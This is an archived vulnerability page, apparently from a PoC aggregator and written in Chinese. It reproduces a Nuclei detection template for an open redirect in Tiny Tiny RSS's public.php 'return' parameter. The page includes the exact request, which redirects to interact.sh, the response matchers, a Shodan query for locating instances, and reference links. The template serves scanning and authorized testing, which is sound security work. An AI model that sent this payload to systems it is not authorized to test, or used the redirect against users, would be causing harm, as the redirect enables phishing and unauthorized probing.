---
title: 'tinytiny-rss-redirect: TinyTiny RSS Open Redirect'
cve: ''
severity: 低危
type: ''
vendor: ''
product: TinyTiny RSS
published: '2026-01-24'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/tinytiny-rss-redirect.yaml
biupoc_url: https://poc.biu.life/ti/0VuMNRVqA4dg0H7oABMk9_MQ0NYFUu3Jq_JVxlL53wLVtKXzJW_Qp4_QWn7kceRfrw0RIdNom7wNuwiUwhA
references:
- https://seclists.org/oss-sec/2019/q1/154
- https://s4e.io/tools/tinytiny-rss-open-redirect-scanner
- https://hackerone.com/reports/503922
- https://pentest-tools.com/vulnerabilities-exploits/tinytiny-rss-open-redirect_28690
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
- https://cve.imfht.com/poc_detail/715a5533f525053229078c03f1be5576573127e6
- https://t3rry1ng.com/blog/nuclei-poc-2026-01-20
---

# tinytiny-rss-redirect: TinyTiny RSS Open Redirect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/0VuMNRVqA4dg0H7oABMk9_MQ0NYFUu3Jq_JVxlL53wLVtKXzJW_Qp4_QWn7kceRfrw0RIdNom7wNuwiUwhA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：TinyTiny RSS
- **收录日期**：2026-01-24
- **PoC 状态**：Public

## 描述

Detected an open redirect vulnerability in Tiny Tiny RSS where the return parameter in public.php was abused to redirect users to an attacker-controlled external URL after the authentication flow.

## PoC

```yaml
id: tinytiny-rss-redirect

info:
  name: TinyTiny RSS Open Redirect
  author: DhiyaneshDk
  severity: low
  description: |
    Detected an open redirect vulnerability in Tiny Tiny RSS where the return parameter in public.php was abused to redirect users to an attacker-controlled external URL after the authentication flow.
  reference:
    - https://seclists.org/oss-sec/2019/q1/155
  metadata:
    verified: true
    max-request: 1
    shodan-query: html:"Tiny Tiny RSS"
  tags: redirect,tiny-tiny,rss,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/public.php?return=http%3a%2f%2finteract.sh%2f&op=login&login=password=&profile=0"

    matchers-condition: and
    matchers:
      - type: regex
        part: header
        regex:
          - '(?m)^(?:Location\s*?:\s*?)(?:https?://|//)?(?:[a-zA-Z0-9\-_\.@]*)interact\.sh.*$'

      - type: status
        status:
          - 302
          - 301
# digest: 4b0a004830460221008e7dd310bc7ace912f32a5eb2f516f14366b0fcb4aa095f660c44a7c9a4f2dc8022100b6c1aeefc0299bbe48c176368890fac6b73cdd49f6c21da114d1c78aee35aa53:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_tinytiny-rss-redirect-tinytiny-rss-open-redirect.yaml`](../../pocs/2026/2026_tinytiny-rss-redirect-tinytiny-rss-open-redirect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/tinytiny-rss-redirect.yaml
- https://seclists.org/oss-sec/2019/q1/154
- https://s4e.io/tools/tinytiny-rss-open-redirect-scanner
- https://hackerone.com/reports/503922
- https://pentest-tools.com/vulnerabilities-exploits/tinytiny-rss-open-redirect_28690
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
- https://cve.imfht.com/poc_detail/715a5533f525053229078c03f1be5576573127e6
- https://t3rry1ng.com/blog/nuclei-poc-2026-01-20
